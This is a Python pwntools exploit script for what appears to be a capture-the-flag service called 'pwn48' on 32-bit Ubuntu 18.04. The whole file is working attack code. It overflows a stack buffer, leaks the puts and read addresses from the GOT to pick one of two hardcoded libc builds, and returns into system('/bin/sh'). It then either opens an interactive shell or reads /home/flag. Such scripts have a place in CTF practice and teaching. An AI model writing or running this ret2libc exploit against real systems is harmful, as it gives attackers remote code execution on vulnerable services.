#!/usr/bin/env python3
"""Exploit the fixed i386/ubuntu:18.04 pwn48 service.

Usage: python3 exp.py HOST [PORT]
"""

import sys
import time
import re
from pwn import *

context.arch = 'i386'
context.log_level = 'info'

args = sys.argv[1:]
shell = '--shell' in args
if shell:
    args.remove('--shell')
if len(args) not in (1, 2):
    raise SystemExit(f'Usage: {sys.argv[0]} HOST [PORT] [--shell]')

host = args[0]
port = int(args[1]) if len(args) == 2 else 6666
io = remote(host, port)
elf = ELF('./pwn', checksec=False)

main = elf.sym['main']
puts_got = elf.got['puts']
read_got = elf.got['read']
puts_plt = elf.plt['puts']
pop_ebx_ret = ROP(elf).find_gadget(['pop ebx', 'ret']).address

# Leak two symbols. The pair identifies the exact libc patch level used by
# either deployed VPS, so the second stage does not depend on LibcSearcher.
payload = flat(
    cyclic(0x6b + 4),
    puts_plt, pop_ebx_ret, puts_got, puts_plt, main, read_got,
)

io.recvuntil(b'O.o?')
io.sendline(payload)

puts = u32(io.recvuntil(b'\xf7')[-4:])
read = u32(io.recvuntil(b'\xf7')[-4:])
log.success(f'puts@libc = {puts:#x}')
log.success(f'read@libc = {read:#x}')

# `read@got` resolves to libc's internal read implementation rather than the
# exported `read` symbol; its offsets below are measured from the live GOT.
# Both values were verified from the two image instances built for deployment.
LIBCS = (
    {'puts': 0x67ca0, 'read': 0x18e30, 'system': 0x3d2e0, 'binsh': 0x17e0af},
    {'puts': 0x67d90, 'read': 0x18eb0, 'system': 0x3d3d0, 'binsh': 0x17e1db},
)

for libc in LIBCS:
    libc_base = puts - libc['puts']
    if read - libc['read'] == libc_base:
        break
else:
    raise RuntimeError('The target libc does not match either deployed image.')

log.success(f'libc base = {libc_base:#x}')
system = libc_base + libc['system']
bin_sh = libc_base + libc['binsh']

payload = cyclic(0x6b+4) + p32(system) + p32(main) + p32(bin_sh)

io.sendline(payload)
if shell:
    io.interactive()
else:
    # Keep this command out of the vulnerable program's 200-byte read.
    time.sleep(0.5)
    io.sendline(b'cat /home/flag')
    output = io.recvuntil(b'}', timeout=5)
    flag = re.search(rb'flag\{[^\r\n}]*\}', output)
    if not flag:
        raise RuntimeError('The shell did not return a flag from /home/flag.')
    log.success(flag.group().decode())
    io.close()
